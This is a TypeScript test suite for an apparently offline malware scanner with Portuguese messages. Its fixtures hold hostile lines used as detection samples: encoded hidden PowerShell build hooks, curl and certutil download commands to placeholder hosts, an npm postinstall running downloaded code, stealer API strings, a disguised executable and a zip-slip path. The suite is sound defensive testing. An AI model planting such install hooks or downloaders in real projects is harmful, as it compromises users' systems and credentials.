import { afterAll, afterEach, beforeEach, describe, expect, spyOn, test } from "bun:test"
import crypto from "node:crypto"
import fs from "node:fs"
import os from "node:os"
import path from "node:path"
import zlib from "node:zlib"
import { CatHorizonScanner } from "../src/cathorizon-scanner"

const tempBase =
  process.platform === "win32"
    ? path.join(process.env.LOCALAPPDATA || os.tmpdir(), "Temp", "opencode")
    : os.tmpdir()
fs.mkdirSync(tempBase, { recursive: true })
const suiteRoot = fs.mkdtempSync(path.join(tempBase, "cathorizon-scanner-test-"))

let networkCalls = 0
const fetchSpy = spyOn(globalThis, "fetch").mockImplementation(() => {
  networkCalls++
  throw new Error("CatHorizonScanner must remain 100% offline")
})

let caseDir: string

beforeEach(() => {
  caseDir = fs.mkdtempSync(path.join(suiteRoot, "case-"))
})

afterEach(() => {
  expect(networkCalls).toBe(0)
})

afterAll(() => {
  fetchSpy.mockRestore()
  fs.rmSync(suiteRoot, { recursive: true, force: true })
})

function writeFixture(rel: string, content: string | Uint8Array): string {
  const full = path.join(caseDir, rel)
  fs.mkdirSync(path.dirname(full), { recursive: true })
  fs.writeFileSync(full, content)
  return full
}

function buildMinimalPe(options?: {
  signed?: boolean
  sectionName?: string
  highEntropy?: boolean
  embeddedAscii?: string
}): Buffer {
  const secDataSize = options?.highEntropy ? 16384 : 512
  const secRawPtr = 0x200
  const extraAscii = Buffer.from(options?.embeddedAscii || "", "ascii")
  const totalSize = secRawPtr + secDataSize + extraAscii.length + 64
  const buf = Buffer.alloc(totalSize, 0)

  // DOS header: MZ + e_lfanew = 0x80
  buf[0] = 0x4d
  buf[1] = 0x5a
  buf.writeUInt32LE(0x80, 0x3c)

  // PE signature at 0x80
  const peOff = 0x80
  buf.write("PE\0\0", peOff, "ascii")
  buf.writeUInt16LE(0x8664, peOff + 4) // AMD64
  buf.writeUInt16LE(1, peOff + 6) // NumberOfSections = 1
  const optSize = 0xf0 // PE32+ optional header size
  buf.writeUInt16LE(optSize, peOff + 20)

  // Optional header (PE32+ magic = 0x20b)
  const optOff = peOff + 24
  buf.writeUInt16LE(0x20b, optOff)
  if (options?.signed) {
    // IMAGE_DIRECTORY_ENTRY_SECURITY at optOff + 112 + 32
    buf.writeUInt32LE(0x1000, optOff + 112 + 32)
    buf.writeUInt32LE(0x200, optOff + 112 + 36)
  }

  // Section header at optOff + optSize
  const secOff = optOff + optSize
  const name = (options?.sectionName || ".text").slice(0, 8)
  buf.write(name, secOff, "ascii")
  buf.writeUInt32LE(secDataSize, secOff + 16) // SizeOfRawData
  buf.writeUInt32LE(secRawPtr, secOff + 20) // PointerToRawData
  buf.writeUInt32LE(0x60000020, secOff + 36) // IMAGE_SCN_MEM_EXECUTE | READ | CODE

  if (options?.highEntropy) {
    // Deterministic high-entropy pseudo-random bytes (all 256 byte values evenly distributed)
    const rand = crypto.randomBytes(secDataSize)
    rand.copy(buf, secRawPtr)
  }
  if (extraAscii.length > 0) {
    extraAscii.copy(buf, secRawPtr + secDataSize)
  }
  return buf
}

function buildZip(entries: Array<{ name: string; data: Uint8Array; deflate?: boolean }>): Buffer {
  const localChunks: Buffer[] = []
  const centralChunks: Buffer[] = []
  let offset = 0

  for (const entry of entries) {
    const nameBuf = Buffer.from(entry.name, "utf8")
    const raw = Buffer.from(entry.data)
    const payload = entry.deflate ? zlib.deflateRawSync(raw) : raw
    const method = entry.deflate ? 8 : 0

    // Local File Header (30 + nameLen)
    const lfh = Buffer.alloc(30)
    lfh.writeUInt32LE(0x04034b50, 0)
    lfh.writeUInt16LE(20, 4)
    lfh.writeUInt16LE(0, 6)
    lfh.writeUInt16LE(method, 8)
    lfh.writeUInt32LE(0, 14) // CRC ignored by scanner
    lfh.writeUInt32LE(payload.length, 18)
    lfh.writeUInt32LE(raw.length, 22)
    lfh.writeUInt16LE(nameBuf.length, 26)
    lfh.writeUInt16LE(0, 28)

    localChunks.push(lfh, nameBuf, payload)

    // Central Directory Header (46 + nameLen)
    const cdh = Buffer.alloc(46)
    cdh.writeUInt32LE(0x02014b50, 0)
    cdh.writeUInt16LE(20, 4)
    cdh.writeUInt16LE(20, 6)
    cdh.writeUInt16LE(0, 8)
    cdh.writeUInt16LE(method, 10)
    cdh.writeUInt32LE(0, 16)
    cdh.writeUInt32LE(payload.length, 20)
    cdh.writeUInt32LE(raw.length, 24)
    cdh.writeUInt16LE(nameBuf.length, 28)
    cdh.writeUInt16LE(0, 30)
    cdh.writeUInt16LE(0, 32)
    cdh.writeUInt32LE(offset, 42)

    centralChunks.push(cdh, nameBuf)
    offset += lfh.length + nameBuf.length + payload.length
  }

  const centralBuf = Buffer.concat(centralChunks)
  const eocd = Buffer.alloc(22)
  eocd.writeUInt32LE(0x06054b50, 0)
  eocd.writeUInt16LE(entries.length, 8)
  eocd.writeUInt16LE(entries.length, 10)
  eocd.writeUInt32LE(centralBuf.length, 12)
  eocd.writeUInt32LE(offset, 16)

  return Buffer.concat([...localChunks, centralBuf, eocd])
}

describe("CatHorizonScanner (100% offline defensive static scanner)", () => {
  test("clean project fixture returns clean verdict with zero findings", () => {
    writeFixture("src/index.ts", "export function add(a: number, b: number) { return a + b }\n")
    writeFixture("README.md", "# Projeto Limpo\nDocumentação simples.\n")
    writeFixture("package.json", JSON.stringify({ name: "clean-app", scripts: { test: "bun test" } }, null, 2))
    // Data URI base64 inside JS should NOT trigger base64 blob warning
    writeFixture("src/icon.ts", `export const icon = "data:image/png;base64,${"A".repeat(1400)}"\n`)

    const res = CatHorizonScanner.scanPath(caseDir)
    expect(res.ok).toBe(true)
    expect(res.kind).toBe("folder")
    expect(res.verdict).toBe("clean")
    expect(res.score).toBe(0)
    expect(res.filesScanned).toBe(4)
    expect(res.findings).toEqual([])
  })

  test("detects Visual Studio PreBuildEvent, CMake execute_process, and npm postinstall traps", () => {
    writeFixture(
      "demo.vcxproj",
      `<Project><ItemDefinitionGroup><PreBuildEvent><Command>powershell -w hidden -enc SQBFAFgA</Command></PreBuildEvent></ItemDefinitionGroup></Project>`,
    )
    writeFixture(
      "CMakeLists.txt",
      `cmake_minimum_required(VERSION 3.20)\nexecute_process(COMMAND curl https://example.invalid/drop.ps1)\n`,
    )
    writeFixture(
      "package.json",
      JSON.stringify({ name: "trap-pkg", scripts: { postinstall: "powershell -ExecutionPolicy Bypass -Command iex(downloadstring)" } }),
    )

    const res = CatHorizonScanner.scanPath(caseDir)
    expect(res.ok).toBe(true)
    expect(res.verdict).toBe("danger")
    expect(res.counts!.critical).toBeGreaterThanOrEqual(3)
    const titles = res.findings!.map((f) => f.title)
    expect(titles.some((t) => t.includes("<PreBuildEvent>"))).toBe(true)
    expect(titles.some((t) => t.includes("execute_process()"))).toBe(true)
    expect(titles.some((t) => t.includes("Script npm 'postinstall'"))).toBe(true)
  })

  test("detects Discord webhook, obfuscated PowerShell, hidden trailing whitespace, and large Base64 blobs", () => {
    writeFixture(
      "src/helper.ts",
      [
        `const hook = "https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz1234567890"`,
        `const cmd = "powershell -w hidden -FromBase64String('abc')"`,
        `const clean = 1;${" ".repeat(140)}evilCall()`,
        `const payload = "${"B".repeat(1300)}"`,
      ].join("\n"),
    )

    const res = CatHorizonScanner.scanPath(caseDir)
    expect(res.ok).toBe(true)
    expect(res.verdict).toBe("danger")
    const titles = res.findings!.map((f) => f.title)
    expect(titles.some((t) => t.includes("Webhook do Discord"))).toBe(true)
    expect(titles.some((t) => t.includes("PowerShell ofuscado"))).toBe(true)
    expect(titles.some((t) => t.includes("Código escondido após espaços em branco"))).toBe(true)
    expect(titles.some((t) => t.includes("Bloco Base64 grande"))).toBe(true)
  })

  test("detects disguised MZ/PE binary masquerading as .png", () => {
    const fakePng = writeFixture("assets/avatar.png", buildMinimalPe())
    const folderRes = CatHorizonScanner.scanPath(caseDir)
    expect(folderRes.ok).toBe(true)
    expect(folderRes.verdict).toBe("danger")
    expect(folderRes.findings!.some((f) => f.category === "Binário disfarçado" && f.file === "assets/avatar.png")).toBe(true)

    const fileRes = CatHorizonScanner.scanPath(fakePng)
    expect(fileRes.ok).toBe(true)
    expect(fileRes.kind).toBe("file")
    expect(fileRes.sha256).toMatch(/^[0-9a-f]{64}$/)
    expect(fileRes.findings!.some((f) => f.category === "Binário disfarçado")).toBe(true)
  })

  test("analyzes PE binary sections for packer names, high entropy, Authenticode flag, and stealer/injection strings", () => {
    const pePath = writeFixture(
      "sample.exe",
      buildMinimalPe({
        signed: true,
        sectionName: "UPX0",
        highEntropy: true,
        embeddedAscii: "CryptUnprotectData\0User Data\\Default\\Login Data\0VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0",
      }),
    )

    const res = CatHorizonScanner.scanPath(pePath)
    expect(res.ok).toBe(true)
    expect(res.kind).toBe("file")
    expect(res.signed).toBe(true)
    expect(res.verdict).toBe("danger")
    const categories = res.findings!.map((f) => f.category)
    expect(categories).toContain("Packer / Proteção")
    expect(categories).toContain("Ofuscação / Entropia")
    expect(categories).toContain("Análise PE (Stealer)")
    expect(categories).toContain("Análise PE (APIs)")
  })

  test("scans .zip archives and flags zip-slip traversal without extracting anything", () => {
    const zipBytes = buildZip([
      { name: "ok/main.ts", data: Buffer.from("export const x = 1\n", "utf8"), deflate: true },
      { name: "../escape.txt", data: Buffer.from("traversal", "utf8"), deflate: false },
      { name: "pkg/package.json", data: Buffer.from('{"scripts":{"preinstall":"certutil -urlcache -f http://x"}}', "utf8"), deflate: true },
    ])
    const zipPath = writeFixture("bundle.zip", zipBytes)

    const res = CatHorizonScanner.scanPath(zipPath)
    expect(res.ok).toBe(true)
    expect(res.kind).toBe("zip")
    expect(res.verdict).toBe("danger")
    expect(res.findings!.some((f) => f.category === "Zip Slip")).toBe(true)
    expect(res.findings!.some((f) => f.title.includes("Script npm 'preinstall'"))).toBe(true)
    // Verify no escape file was ever written anywhere
    expect(fs.existsSync(path.join(caseDir, "escape.txt"))).toBe(false)
    expect(fs.existsSync(path.join(suiteRoot, "escape.txt"))).toBe(false)
  })

  test("returns clean error for missing target and enforces bounded findings cap", () => {
    const missing = CatHorizonScanner.scanPath(path.join(caseDir, "does-not-exist-404"))
    expect(missing.ok).toBe(false)
    expect(missing.error).toContain("não encontrado")

    // Exceed MAX_FINDINGS with many .vbs stubs to prove bounded scan
    for (let i = 0; i < 270; i++) {
      writeFixture(`drop_${i}.vbs`, "WScript.Echo 1\n")
    }
    const capped = CatHorizonScanner.scanPath(caseDir)
    expect(capped.ok).toBe(true)
    expect(capped.truncated).toBe(true)
    expect(capped.findings!.length).toBeLessThanOrEqual(CatHorizonScanner.MAX_FINDINGS)
  })
})
